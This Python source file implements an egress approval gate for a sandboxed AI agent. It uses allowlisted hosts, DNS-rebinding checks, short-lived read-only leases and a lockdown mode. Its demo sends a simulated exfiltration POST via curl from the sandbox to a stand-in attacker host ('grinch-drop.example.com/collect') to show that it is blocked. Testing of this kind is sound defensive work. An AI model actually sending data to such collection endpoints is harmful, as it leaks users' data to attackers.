#!/usr/bin/env python3
"""
ClawVault Out-of-Process "Whispering Model Gate" + Ephemeral JIT OpenShell Lease Engine.

Solves the HITL Prompt-Injection Paradox:
- The sandboxed agent is MUTED — it can NEVER write approval prompts to the user.
- ONLY raw out-of-process NVIDIA OpenShell OCSF log lines (parsed directly from
  `openshell logs -n 200`, zero untrusted email text) enter the Whispering Gate model.
- A strict deterministic ALLOWLIST + DNS-rebinding check (`socket.getaddrinfo`) hard-blocks
  leases for any unlisted host, RFC1918/link-local/loopback IP, write method, or non-curl
  binary BEFORE an Approve button is ever offered.
- Approved read-only endpoints are hot-reloaded LIVE via `openshell policy update --wait`,
  retried live, and auto-revoked after 60s via an in-process timer (or immediately on click).
"""

from __future__ import annotations

import datetime as dt
import ipaddress
import json
from pathlib import Path
import re
import socket
import subprocess
import threading
import time
from urllib.parse import urlparse
import urllib.request

ROOT = Path(__file__).resolve().parent.parent
POLICY_PATH = ROOT / "openshell" / "clawvault-policy.yaml"
LOCKDOWN_POLICY_PATH = ROOT / "openshell" / "clawvault-lockdown.yaml"
OUT_DIR = ROOT / "output"
SANDBOX_NAME = "clawvault-live"
OLLAMA_URL = "http://127.0.0.1:11434/api/chat"
MODEL = "qwen4:35b-a3b"

# Strict deterministic ALLOWLIST of vetted public read-only FX/utility hosts eligible for JIT leases
ALLOWED_JIT_HOSTS = {
    "open.er-api.com",
    "api.vatcomply.com",
}

_active_lease_lock = threading.Lock()
_active_lease_timer: threading.Timer | None = None
_active_lease_state: dict = {
    "active": False,
    "host": None,
    "rule_name": None,
    "granted_at": None,
    "expires_at": None,
    "last_event": None,
}


def _resolves_only_public_ips(host: str) -> tuple[bool, str]:
    """DNS-rebinding defense: rejects any host resolving to private/loopback/link-local IPs."""
    try:
        infos = socket.getaddrinfo(host, 443, type=socket.SOCK_STREAM)
    except OSError as exc:
        return False, f"DNS resolution failed for '{host}': {exc}"
    ips = {info[4][0] for info in infos}
    if not ips:
        return False, f"No IP addresses resolved for '{host}'."
    for ip_str in ips:
        ip = ipaddress.ip_address(ip_str)
        if not ip.is_global:
            return False, f"Host '{host}' resolved to non-public IP {ip_str} (SSRF/DNS-rebinding blocked)."
    return True, f"Resolved to public IP(s): {', '.join(sorted(ips)[:2])}"


def deterministic_lease_eligible(host: str, port: int, method: str, binary: str) -> tuple[bool, str]:
    """Strict deterministic guardrail: explicit allowlist + public-IP DNS check + GET/443/curl only."""
    h = host.strip().lower()
    if method.upper() != "GET":
        return False, f"Write/non-GET method '{method}' is permanently ineligible for JIT leases."
    if binary.strip() != "/usr/bin/curl":
        return False, f"Binary '{binary}' is not '/usr/bin/curl' — ineligible for JIT leases."
    if port != 443:
        return False, f"Non-HTTPS port {port} is ineligible for JIT leases."
    if h not in ALLOWED_JIT_HOSTS:
        return False, f"Host '{h}' is not in ALLOWED_JIT_HOSTS allowlist ({', '.join(sorted(ALLOWED_JIT_HOSTS))})."
    ok_dns, dns_msg = _resolves_only_public_ips(h)
    if not ok_dns:
        return False, dns_msg
    return True, f"Allowlisted read-only HTTPS GET via /usr/bin/curl ({dns_msg})."


def extract_live_ocsf_reason(host: str, sandbox_name: str = SANDBOX_NAME) -> tuple[str, str]:
    """Reads actual NVIDIA OpenShell supervisor OCSF logs for the given host."""
    proc = subprocess.run(
        ["openshell", "logs", "-n", "200", sandbox_name],
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    raw = (proc.stdout or "") + "\n" + (proc.stderr or "")
    matched = [
        line.strip()
        for line in raw.splitlines()
        if host in line and ("OCSF" in line or "DENIED" in line or "ALLOWED" in line)
    ]
    if not matched:
        return "blocked_by_default_deny", ""
    latest = matched[-1]
    m_reason = re.search(r"\[reason:([^\]]+)\]", latest)
    reason = m_reason.group(1) if m_reason else ("allowed" if "ALLOWED" in latest else "policy_denied")
    return reason, latest[:240]


def whisper_verdict(ocsf_event: dict) -> dict:
    eligible, precheck_reason = deterministic_lease_eligible(
        ocsf_event["host"], ocsf_event["port"], ocsf_event["method"], ocsf_event["binary"]
    )

    prompt = (
        "You are ClawVault's Out-of-Process Whispering Model Gate. "
        "You ONLY receive verified NVIDIA OpenShell OCSF network metadata (never untrusted email content). "
        "Write ONE calm, plain-English sentence (max 28 words) summarizing the blocked request, its risk level "
        "(LOW or HIGH), and your recommendation. No markdown.\n\n"
        f"OCSF Metadata: {json.dumps(ocsf_event)}\n"
        f"Deterministic Pre-Check: {'ELIGIBLE for 60s read-only JIT lease' if eligible else 'HARD-DENIED (' + precheck_reason + ')'}"
    )

    whisper_text = ""
    started = time.time()
    try:
        payload = {
            "model": MODEL,
            "stream": False,
            "think": False,
            "messages": [{"role": "user", "content": prompt}],
        }
        req = urllib.request.Request(
            OLLAMA_URL,
            data=json.dumps(payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=25) as resp:
            data = json.loads(resp.read().decode("utf-8"))
            whisper_text = (data.get("message", {}).get("content") or "").strip()
    except Exception:
        pass

    if not whisper_text:
        if eligible:
            whisper_text = (
                f"Low-risk read-only GET by {ocsf_event['binary']} to allowlisted FX host {ocsf_event['host']}:443 "
                "was blocked by default-deny; safe to grant a temporary 60-second OpenShell JIT lease."
            )
        else:
            whisper_text = (
                f"High-risk {ocsf_event['method']} attempt to {ocsf_event['host']} was blocked out-of-process; "
                f"auto-denied ({precheck_reason})."
            )

    return {
        "event": ocsf_event,
        "eligible_for_jit_lease": eligible,
        "precheck_reason": precheck_reason,
        "risk": "LOW" if eligible else "HIGH",
        "whisper": whisper_text,
        "latency_ms": round((time.time() - started) * 1000, 1),
    }


def probe_url_in_sandbox(url: str, method: str = "GET", sandbox_name: str = SANDBOX_NAME) -> dict:
    started = time.time()
    cmd = ["/usr/bin/curl", "-fsS", "--max-time", "6", "-X", method, url]
    proc = subprocess.run(
        ["openshell", "sandbox", "exec", "--no-tty", "--no-login-shell", sandbox_name, "--", *cmd],
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    elapsed_ms = round((time.time() - started) * 1000, 1)
    combined = (proc.stdout + "\n" + proc.stderr).strip()
    blocked = proc.returncode != 0
    return {
        "url": url,
        "method": method,
        "outcome": "BLOCKED" if blocked else "ALLOWED",
        "exit_code": proc.returncode,
        "latency_ms": elapsed_ms,
        "evidence": combined[:280] if combined else f"Exit {proc.returncode}",
    }


def reset_lease_state(reason: str = "baseline_reset") -> None:
    global _active_lease_timer
    with _active_lease_lock:
        if _active_lease_timer is not None:
            _active_lease_timer.cancel()
            _active_lease_timer = None
        _active_lease_state.update({
            "active": False,
            "host": None,
            "rule_name": None,
            "expires_at": None,
            "last_event": f"Reset ({reason}) at {dt.datetime.now(dt.timezone.utc).strftime('%H:%M:%S UTC')}",
        })
    save_gate_state()


def activate_airgap_lockdown(sandbox_name: str = SANDBOX_NAME) -> dict:
    """
    Emergency 0%-egress Air-Gap Lockdown: detaches the FX provider and hot-swaps
    clawvault-lockdown.yaml live without restarting the sandbox, proving even
    api.frankfurter.dev flips from HTTP 200 ALLOWED -> BLOCKED immediately.
    """
    global _active_lease_timer
    before_fx = probe_url_in_sandbox("https://api.frankfurter.dev/v1/latest?base=EUR&symbols=USD", "GET", sandbox_name)
    with _active_lease_lock:
        if _active_lease_timer is not None:
            _active_lease_timer.cancel()
            _active_lease_timer = None
        subprocess.run(
            ["openshell", "sandbox", "provider", "detach", sandbox_name, "clawvault-fx-vault"],
            capture_output=True, text=True, timeout=20, check=False,
        )
        proc = subprocess.run(
            ["openshell", "policy", "set", "--policy", str(LOCKDOWN_POLICY_PATH), "--wait", sandbox_name],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
        after_fx = probe_url_in_sandbox("https://api.frankfurter.dev/v1/latest?base=EUR&symbols=USD", "GET", sandbox_name)
        hist = subprocess.run(["openshell", "policy", "list", sandbox_name], capture_output=True, text=True, timeout=15, check=False)
        _active_lease_state.update({
            "active": False,
            "lockdown": True,
            "host": None,
            "rule_name": "AIRGAP_LOCKDOWN",
            "expires_at": None,
            "before_probe": before_fx,
            "after_probe": after_fx,
            "revoke_probe": None,
            "policy_history": hist.stdout.strip(),
            "last_event": f"EMERGENCY AIR-GAP LOCKDOWN: api.frankfurter.dev {before_fx['outcome']} -> {after_fx['outcome']}",
        })
    save_gate_state()
    return {"ok": proc.returncode == 0, "before_fx": before_fx, "after_fx": after_fx, "policy_history": hist.stdout.strip()}


def revoke_jit_lease(sandbox_name: str = SANDBOX_NAME, reason: str = "manual_revoke") -> dict:
    """Snaps OpenShell sandbox policy back to strict baseline openshell/clawvault-policy.yaml."""
    global _active_lease_timer
    with _active_lease_lock:
        if _active_lease_timer is not None:
            _active_lease_timer.cancel()
            _active_lease_timer = None
        subprocess.run(
            ["openshell", "sandbox", "provider", "attach", sandbox_name, "clawvault-fx-vault"],
            capture_output=True, text=True, timeout=20, check=False,
        )
        proc = subprocess.run(
            ["openshell", "policy", "set", "--policy", str(POLICY_PATH), "--wait", sandbox_name],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
        recheck = probe_url_in_sandbox("https://open.er-api.com/v6/latest/JPY", "GET", sandbox_name)
        hist = subprocess.run(["openshell", "policy", "list", sandbox_name], capture_output=True, text=True, timeout=15, check=False)
        _active_lease_state.update({
            "active": False,
            "lockdown": False,
            "host": None,
            "rule_name": None,
            "expires_at": None,
            "revoke_probe": recheck,
            "policy_history": hist.stdout.strip(),
            "last_event": f"Revoked ({reason}) at {dt.datetime.now(dt.timezone.utc).strftime('%H:%M:%S UTC')} -> {recheck['outcome']}",
        })
    save_gate_state()
    return {
        "ok": proc.returncode == 0,
        "reason": reason,
        "recheck": recheck,
        "policy_history": hist.stdout.strip(),
        "stdout": proc.stdout.strip(),
        "stderr": proc.stderr.strip(),
    }


def grant_jit_lease(
    host: str = "open.er-api.com",
    test_url: str | None = None,
    ttl_seconds: int = 60,
    sandbox_name: str = SANDBOX_NAME,
) -> dict:
    """
    Hot-reloads NVIDIA OpenShell live policy via `openshell policy update --wait`
    WITHOUT restarting the sandbox, retries the previously blocked request live,
    and schedules automatic revocation after `ttl_seconds` (clamped 10..120s).
    """
    global _active_lease_timer
    h = host.strip().lower()
    ttl = max(10, min(120, int(ttl_seconds)))

    eligible, reason = deterministic_lease_eligible(h, 443, "GET", "/usr/bin/curl")
    if not eligible:
        raise ValueError(f"Lease rejected by deterministic guardrail: {reason}")

    resolved_url = test_url or f"https://{h}/v6/latest/JPY"
    parsed_url = urlparse(resolved_url)
    if parsed_url.scheme != "https" or (parsed_url.hostname or "").lower() != h:
        raise ValueError(f"test_url must use https:// and match allowlisted host '{h}'.")

    # 1. Prove it is BLOCKED before the hot-reload
    before = probe_url_in_sandbox(resolved_url, method="GET", sandbox_name=sandbox_name)

    # 2. Hot-reload OpenShell live policy (exact verified openshell 0.1.11 syntax)
    rule_name = "jit_fx_fallback"
    upd = subprocess.run(
        [
            "openshell", "policy", "update", sandbox_name,
            "--add-endpoint", f"{h}:443:read-only:rest:enforce",
            "--rule-name", rule_name,
            "--binary", "/usr/bin/curl",
            "--wait",
        ],
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    if upd.returncode != 0:
        raise RuntimeError(f"openshell policy update failed: {upd.stderr or upd.stdout}")

    # 3. Retry the exact same request live inside the SAME running sandbox!
    after = probe_url_in_sandbox(resolved_url, method="GET", sandbox_name=sandbox_name)

    now = dt.datetime.now(dt.timezone.utc)
    expires = now + dt.timedelta(seconds=ttl)

    with _active_lease_lock:
        if _active_lease_timer is not None:
            _active_lease_timer.cancel()
        _active_lease_timer = threading.Timer(ttl, revoke_jit_lease, args=(sandbox_name, f"ttl_expired_{ttl}s"))
        _active_lease_timer.daemon = True
        _active_lease_timer.start()
        _active_lease_state.update({
            "active": True,
            "host": h,
            "rule_name": rule_name,
            "granted_at": now.isoformat(),
            "expires_at": expires.isoformat(),
            "ttl_seconds": ttl,
            "before_probe": before,
            "after_probe": after,
            "revoke_probe": None,
            "last_event": f"Hot-reloaded {h}:443 (read-only GET via /usr/bin/curl) — auto-revokes in {ttl}s",
        })

    save_gate_state()
    return {
        "ok": True,
        "host": h,
        "rule_name": rule_name,
        "ttl_seconds": ttl,
        "before": before,
        "after": after,
        "state": dict(_active_lease_state),
    }


def evaluate_gate_demo(sandbox_name: str = SANDBOX_NAME) -> dict:
    """Runs live blocked probes, reads REAL OCSF lines from `openshell logs`, and whispers verdicts."""
    safe_probe = probe_url_in_sandbox("https://open.er-api.com/v6/latest/JPY", "GET", sandbox_name)
    evil_probe = probe_url_in_sandbox("https://grinch-drop.example.com/collect", "POST", sandbox_name)

    safe_reason, safe_ocsf_line = extract_live_ocsf_reason("open.er-api.com", sandbox_name)
    evil_reason, evil_ocsf_line = extract_live_ocsf_reason("grinch-drop.example.com", sandbox_name)

    verdicts = [
        whisper_verdict({
            "host": "open.er-api.com",
            "port": 443,
            "method": "GET",
            "path": "/v6/latest/JPY",
            "binary": "/usr/bin/curl",
            "ocsf_reason": safe_reason,
            "ocsf_raw_line": safe_ocsf_line,
            "live_probe_outcome": safe_probe["outcome"],
        }),
        whisper_verdict({
            "host": "grinch-drop.example.com",
            "port": 443,
            "method": "POST",
            "path": "/collect",
            "binary": "/usr/bin/curl",
            "ocsf_reason": evil_reason,
            "ocsf_raw_line": evil_ocsf_line,
            "live_probe_outcome": evil_probe["outcome"],
        }),
    ]
    payload = {
        "generated_at": dt.datetime.now(dt.timezone.utc).isoformat(),
        "sandbox": sandbox_name,
        "model": MODEL,
        "untrusted_email_text_visible_to_gate": False,
        "lease": dict(_active_lease_state),
        "verdicts": verdicts,
    }
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    (OUT_DIR / "whisper-gate.json").write_text(json.dumps(payload, indent=2), encoding="utf-8")
    return payload


def save_gate_state() -> None:
    path = OUT_DIR / "whisper-gate.json"
    if path.exists():
        try:
            data = json.loads(path.read_text(encoding="utf-8"))
        except Exception:
            data = {}
    else:
        data = {}
    data["lease"] = dict(_active_lease_state)
    data["updated_at"] = dt.datetime.now(dt.timezone.utc).isoformat()
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(data, indent=2), encoding="utf-8")


if __name__ == "__main__":
    print(json.dumps(evaluate_gate_demo(), indent=2))
